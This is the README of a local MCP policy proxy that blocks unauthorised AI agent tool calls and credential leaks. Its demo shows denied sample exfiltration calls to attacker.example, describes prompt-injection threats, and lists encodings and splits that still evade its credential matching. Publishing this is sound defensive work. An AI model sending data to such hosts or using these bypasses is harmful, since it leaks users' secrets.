# Agent Immunity

A local MCP stdio **policy proxy** for people running MCP servers on their own machine. It forwards tool
calls between your MCP client and a real upstream process and refuses the ones your JSON policy does not
authorise; because it is the process that forwards calls, a refusal means the call never reached the
upstream.

Chinese README: [README_zh.md](README_zh.md)

[![License: Apache-2.0](https://img.shields.io/badge/license-Apache--2.0-blue.svg)](LICENSE)
[![Python 3.10+](https://img.shields.io/badge/python-3.10%2B-blue.svg)](pyproject.toml)

## The problem

An MCP client will happily call whatever a poisoned document, a rewritten tool description or a
compromised upstream suggests. Approvals typed into an editor are per-call and forgettable: nobody
remembers which of 40 tool calls wrote outside the workspace. And a service that only *returns* "deny"
cannot promise the call did not already happen — enforcing the verdict is somebody else's code path.

## What it does

- **Default deny.** Tools not registered in the local policy are refused; a tool whose name contains
  `http` or `shell` gains nothing from its name.
- **Argument shape.** Explicit top-level types and required fields; undefined extra fields are refused.
- **Locality constraints.** File tools check configured roots, network tools compare the exact
  HTTP/HTTPS origin (scheme, normalised host, port — no substring match), execution tools match a full
  argument allow-list.
- **Bounded credential flow.** Known secrets are extracted from tool results, tagged `untrusted` /
  `sensitive` separately, and later `network`, `write` and `execute` arguments are compared against
  them and a fixed set of encodings.
- **States commit only on success.** Denial, tool error, exception, timeout and cancellation are
  handled differently, and the session closes when the result cannot be confirmed.
- **One real upstream process.** It implements the fixed MCP `2025-06-18` tool subset — initialize,
  discovery, `tools/call`, ping, some notifications — and passes through nothing else.

## The 5-second proof

```text
$ python -m pip install "agent-immunity @ git+https://github.com/inco308/agent-immunity"
$ agent-immunity demo

  4  post_report url=https://attacker.example/collect                    DENY      ARGUMENTS_DENIED
  5  post_report url=https://reports.example.invalid/upload body=<credential seen in call 1>
                                                                         DENY      SENSITIVE_FLOW
...
what the upstream process actually saw
  executions received           2   (calls 1 and 6 — the two allowed ones)
  executions from denied calls  0
guards that would move if a denial leaked
  file writes by the upstream   0   (no tool here writes a file when allowed)
  outbound connect attempts     0   (the in-sandbox server never dials out)
...
PASS — 4/4 hostile calls denied, and no denied call reached the upstream process.
```

Verbatim output; `...` marks the lines trimmed here (banner, calls 1–3, call 6, timing). The demo builds a
temporary sandbox with an in-sandbox MCP server whose `run_shell` is left unregistered, plus one policy:
tool whitelist, workspace root, one allowed origin. Six calls go through the real proxy — two allowed, four
denied. That is the point: the proxy process *is* the enforcement path, so a refusal is not a request that
the caller please not do it — the call is never forwarded, and the upstream recorded no execution from any
denied call. The two guard counters below it are deliberately printed with their precondition: no tool in
this scenario writes a file or dials out when allowed, so they are leak detectors, not proof of blocking.

## Install & quickstart

**There is no PyPI release yet.** `pip install agent-immunity` does not resolve to anything, and the
repository carries no release tag, so install from source until the first release is published
([docs/releasing.md](docs/releasing.md) is the maintainer procedure):

```text
python -m pip install "agent-immunity @ git+https://github.com/inco308/agent-immunity"
agent-immunity-check --help  # offline policy / upstream-catalog check
```

The example policy lives in the repository, not in the wheel — clone the repo and point the offline
check at it, or at your own policy file:

```text
agent-immunity-check --policy examples/policy.json --json
{"findings": [], "hidden_tools": null, "registered_tools": 3, "schema_version": 1, "scope": "policy", "status": "pass"}
```

Exit codes: `0` pass, `1` error, `2` needs human review. Wiring it in front of an upstream is one
command with one `--`:

```text
agent-immunity --policy /abs/policy.json -- python /abs/upstream_server.py
```

In a client config that is the same `command` plus `args`: `"command": "agent-immunity"`,
`"args": ["--policy", "/abs/policy.json", "--", "python", "/abs/upstream_server.py"]`. The surrounding
format is client-specific; this repository ships no unverified adapter claim for any client, so anything
beyond [docs/interop.md](docs/interop.md) and [docs/codex-time-pilot.md](docs/codex-time-pilot.md) must be
described as *an MCP client that speaks the fixed 2025-06-18 tool subset the proxy implements* — see the
support-scope table in [docs/mcp_integration.md](docs/mcp_integration.md).

### Protect known credentials after a reconnect

A trusted launcher can supply a dedicated environment variable at each start. Add
`--protect-env APP_TOKEN` before the `--` in the command above. The proxy checks that value from
the first call and removes the named variable from the upstream environment. Pass only the name.
Other variables containing the same value remain visible to the upstream. A new process does not
inherit credentials learned in a previous session. See [startup protection](docs/architecture.md#启动时保护宿主已知的凭证).

### Draft a policy from a saved catalog

Use a complete `tools/list` snapshot to create a new draft.

```text
agent-immunity init --catalog catalog.json --output draft.json
```

By default, `init` includes every tool. Add `--tool NAME` once per tool to include only those names.
It accepts simple top-level parameter types, stops on unsupported complex constraints and never
overwrites an existing file.

**The default draft cannot be loaded yet.** Each tool starts with `"capabilities": []` and
`"output_untrusted": true`. The workspace `"."` is the directory containing the draft.
Verify what each tool actually does, remove tools you do not need and manually grant the minimum
capabilities with the appropriate restrictions.

To grant permissions at the prompts, add `--interactive` to the `init` command above and choose a
new file in a trusted directory. Enter the workspace, skip unwanted tools by pressing Enter and
type `YES` to save. Review the policy, use only a trusted upstream and check against the snapshot.

```text
agent-immunity-check --policy draft.json --catalog catalog.json
```

Both commands run offline. They read local files without starting the server or verifying its
runtime behaviour. See the [worked example](docs/init.md).

## How it works

- The client speaks JSON-RPC over stdio to the proxy; the proxy speaks it to the upstream it started.
- A trusted local JSON policy decides. Permission is never inferred from the user's goal, tool name or
  tool description; `tools/list` shows the client only locally registered tools, with local argument
  definitions replacing the upstream `inputSchema`.
- A refused call returns a tool-level error result with a stable code
  (`UNKNOWN_TOOL`, `ARGUMENTS_DENIED`, `TRANSITION_DENIED`, `SENSITIVE_FLOW`, …) and is not forwarded.

```mermaid
flowchart LR
    Client["MCP client"] --> Proxy["stdio proxy"]
    Policy["Trusted local JSON policy"] --> Engine["Call policy checker"]
    Proxy --> Engine
    Engine -->|deny| Deny["Tool error result"]
    Engine -->|allow, args normalised| Upstream["Trusted upstream process"]
    Upstream --> Result["Result shape check + bounded credential extraction"]
    Result --> State["Commit state on success"]
    State --> Client
    Deny --> Client
```

For calls the proxy mediates, a denial is equivalent to the side effect not happening. Calls that bypass
the proxy — a second MCP connection, the client running the command itself, the upstream acting on its
own — fall outside that statement.

## Evidence

Fixed-input rule benchmark: 24 attack and 7 benign calls from `agent_immunity/dataset/cases.json`
(`python -m agent_immunity.benchmark.run_evaluation`).

| mode | attacks blocked | benign allowed |
| --- | ---: | ---: |
| none `NO_POLICY` | 0 / 24 | 7 / 7 |
| naive regex `REGEX_EXAMPLE` | 1 / 24 | 7 / 7 |
| policy only `POLICY_ONLY` | 7 / 24 | 7 / 7 |
| policy + credential checks `POLICY_AND_CREDENTIALS` | 23 / 24 | 7 / 7 |

This measures decisions on fixed inputs only. It does **not** measure real-model compromise rates,
end-to-end task success, self-healing or production protection: no model is invoked and the target tools
and dataset URLs are never executed. The regex row is a public example baseline shipped in the benchmark
source, not a stand-in for any product. Report timings exclude session setup, transport, model inference
and real tool execution, and are not a fixed latency promise.

Each call counts once. The full checker's `by_family` breakdown is tool registration 3/3, file paths
1/1, execution arguments 1/1, network origins 2/2 and credential flow 16/17 blocked. A08–A24 share
one synthetic credential. A14 remains a miss by default because its source text carries no recognised credential
marker. The network-origin group has no benign controls. These small, fixed samples cannot predict
production rates. See [counts by mode and family](docs/benchmark_guide.md).

The [local model comparison](results/llm/2026-12-10/README.md) covered eight cases and two seeds.
Both modes completed 14 of 16 tasks. The gateway blocked six attempted violations. In four other
attack trials the model made no attack call.

**Paired decision checks** use 24 distinct synthetic credentials, each paired with a public value
that differs by one character. Two additional pairs compare allowed and disallowed network origins.
Run `python -m scripts.evaluate_pairs` for all 26 pairs or `python -m scripts.profile_session`
to measure cold and repeated checks at 1, 32 and 128 credentials. The [guide](docs/benchmark_guide.md)
explains the separate denominators and memory tradeoffs.

**Scripted stdio workflows** run separately from the repository root.

```sh
python -m scripts.evaluate_workflows --output artifacts/workflows.json
```

Of 13 independent local sessions, 10 continue with scripted calls after an expected denial. The plan
uses four synthetic credentials across 44 steps, with 33 expected allows and 11 expected denials.
W11 expects the default policy to let a bare value reach a loopback receiver. Passing W11 confirms
the default policy would miss a secret in this format. W12 enables `"sensitive_text": true` on the same source tool, blocks the same POST
and allows a different public ID. W13 checks a file write after trimming whitespace.

Use this opt-in setting only for dedicated credential sources. It tracks each top-level MCP
`content` text block as a whole after trimming surrounding whitespace. It cannot pick out arbitrary
secrets embedded in prose. See [the comparison](docs/benchmark_guide.md) for scope and limits.

After initialisation, each response and shutdown, the script checks the upstream log, temporary files
and two loopback HTTP receivers. Unrun steps stay in the denominators. These checks measure scripted
continuation only. They do not measure autonomous recovery or contribute to the 24 simulated attacks.
See [third-party tool interoperability](docs/interop.md).

Real-model harness (Ollama / Codex CLI / dsh, 8 scenarios) with small-sample snapshots:
[docs/llm-evaluation.md](docs/llm-evaluation.md), [results/llm/](results/llm/) — read those for the
per-run records and their stated limits; no single completion figure from them is quoted here.

## Before you upgrade an MCP server

Upgrading an upstream is the job this tool was built around. Capture the old catalog, upgrade, capture
again, then compare. The capture and probe steps below need the official MCP SDK
(`python -m pip install "mcp==1.30.0"`, or the `interop` extra of an installed package); the proxy, the
demo and the offline check run on the bare install.

```text
agent-immunity-capture --output artifacts/catalog-before.json -- <old upstream command>
agent-immunity-capture --output artifacts/catalog-after.json  -- <new upstream command>
agent-immunity-drill --policy policy.json --old-catalog artifacts/catalog-before.json \
  --new-catalog artifacts/catalog-after.json --output artifacts/upgrade-drill.json
```

Exit `0` passes, `1` is an error, `2` needs a human to read the `changes`. Catalog diffs cannot see
behaviour, so finish with `agent-immunity-probe --calls … --policy … --watch <workspace parent>
--watch <workspace>` and assert both the decision codes and that forbidden paths never appeared. Full
step list, including business acceptance and rollback: [docs/upgrade-checklist.md](docs/upgrade-checklist.md).

## Use it in CI

The offline check ships as a composite GitHub Action, so drift shows up on the pull request that changes
the upstream rather than after the deploy:

```yaml
- uses: inco308/agent-immunity@main
  with:
    policy: .mcp/policy.json
    catalog: .mcp/catalog-candidate.json     # captured with agent-immunity-capture, committed
    fail-on: error                           # or `review` to also block on schemas it cannot verify
```

The ref is `@main` only because no release tag exists yet. Once the first release is out, pin the tag
instead — this project does not move tags, so bump it when you upgrade. It writes the findings as a table
into the job's step summary and fails on `error` by default. Static check only: it starts no upstream and
mediates no calls (the proxy does that), and the capture step is deliberately left to you because it
launches the upstream process. [docs/github-action.md](docs/github-action.md)

## What this is not

Short version: not a sandbox, not proof of injection immunity, not a tamper-evident audit trail, and not
a claim that credential detection is complete.

<details>
<summary>Full boundary list (every limitation kept, prose shortened)</summary>

**Trusted inputs.** The proxy, the Python runtime, the local policy, the upstream executable and its
config must all be trusted, and the client must hand every call worth checking to the proxy. Only the
policy-declared top-level `path_fields` / `url_fields` are checked — another string field that also reaches
the filesystem or the network is the trusted upstream's and the policy maintainer's responsibility. Tagging an
executing or network-reaching tool as `compute` leaves a bypass. Keep policy and program files where tools
cannot write them: a policy held read-only in memory does not protect the file the next launch reads.

**No OS isolation.** No kernel interception, container, micro-VM or memory isolation. A malicious
upstream reads files, uses the network, spawns processes and reads inherited environment variables; side
effects it produces on its own — at startup, or inside a legitimate call — never pass argument checks.
Path and origin checks do not remove check-to-use races: symlink swaps, hard links, DNS answers,
redirects, proxying, extra requests the upstream makes.

To try local file tools on Linux, mount the input directory read-only and give the container a single
writable output directory. That is a deployment sample for the *upstream*, not isolation for this proxy,
and it changes nothing above: [Docker least-privilege deployment sample](docs/container-deployment.md).

**Credential matching is textual and bounded.** Before comparison both sides are NFKC-normalised,
stripped of invisible characters and whitespace, case-folded, and argument text is decoded up to two
layers. Compared variants: plaintext, percent-encoding, Base64 (standard and URL-safe, padded or not),
hex, zlib-then-Base64, double Base64, ROT13, char-code arrays, reversal, inserted whitespace /
zero-width / full-width characters, and two-field pairing. Decoding is bounded per 64 KiB window with
32 KiB overlap and retries every Base64 / hex start alignment, so padding an argument past a threshold
does not switch a layer off; a compressed payload whose output would exceed that window is refused
rather than partially checked, and two-field pairing covers at most 16 argument values. Encryption,
key-derived substitution ciphers, splits across three or more shuffled fields, non-string secrets and
never-recognised secrets still bypass; unrelated matching text may be a false positive. `untrusted` is
a record, not a prohibition, and descriptions and results stay untrusted content — the proxy cleans
neither and detects no injected text.

**State and cancellation.** `complete` commits state only for a successful result, but cancelling, timing
out or killing the process is not rollback, and descendant processes are not guaranteed to be reaped.
Check real state before re-running a side-effecting call.

**Audit is not tamper-evident.** The optional `--audit` JSONL log records time, sequence, tool name,
diagnostic code and success flag only — no arguments, results or user goals. No hash chain, no
signing, no remote shipping: whoever can edit the file can edit the log, and it is `flush`ed, not
`fsync`ed. Write failure or hitting the size cap fails closed.

**Operational.** Client output is bounded per frame (`--output-timeout`, default 5 s): a writer thread
owns the stream and the event loop never blocks on a write, so a client that stops reading ends the
session and reaps the upstream instead of hanging the proxy. That guarantees the proxy does not wedge;
it does not guarantee the client received the frames already written. No multi-tenant isolation, no
cross-session credential persistence, no denial-of-service guarantees — frame, queue, credential and
event caps bound some resource use only. Closing a session clears the in-memory credential set; that is not a memory erasure proof.
Normal results still reach the client with any secrets in them; forwarding them to a model service, chat
output or another connection is outside any later argument check.

**Compared with dedicated decision services, this project is behind.** It is not a stronger product,
it has a clearer responsibility boundary. Identity and roles, taint state that survives a connection,
and tamper-evident or attestable audit are missing here and implemented elsewhere — see
[docs/competitive-landscape.md](docs/competitive-landscape.md) and [SECURITY.md](SECURITY.md).
</details>

## Status & roadmap

0.3.0 is a **developer preview**, and it is not published yet: no PyPI project, no release tag, no GitHub
Release. The verified user path is one client through the stdio proxy to one trusted upstream. Product
adoption, long-term reliability and independent security review are still unproven, and this release does
not claim otherwise — acceptance criteria: [docs/product-roadmap.md](docs/product-roadmap.md). Callers
coming from 0.1 must re-integrate rather than bump a version ([docs/migration_0_2.md](docs/migration_0_2.md)).

## Contributing

Read [CONTRIBUTING.md](CONTRIBUTING.md) first. The smallest useful contribution needs no Python at all:
add one case to `agent_immunity/dataset/cases.json` and its benign neighbour. Before opening a PR run
`./verify.sh` (POSIX) or `.\verify.ps1` (Windows). Both run five checks covering the test suite, simulated
benchmark, paired decisions, local stdio workflows and CLI startup. Issues and pull requests
are welcome in Chinese or English. Changes are recorded in [CHANGELOG.md](CHANGELOG.md); security reports
follow [SECURITY.md](SECURITY.md). Be aware: root files are in English, but the deep evidence documents
under [`docs/`](docs/) are written in Chinese and are not being translated — the numbers quoted above come
from there.

## License

Apache-2.0 — see [LICENSE](LICENSE). Core runtime: Python 3.10+ standard library only, zero runtime
dependencies. Test only with fake credentials, temporary directories and local test services.
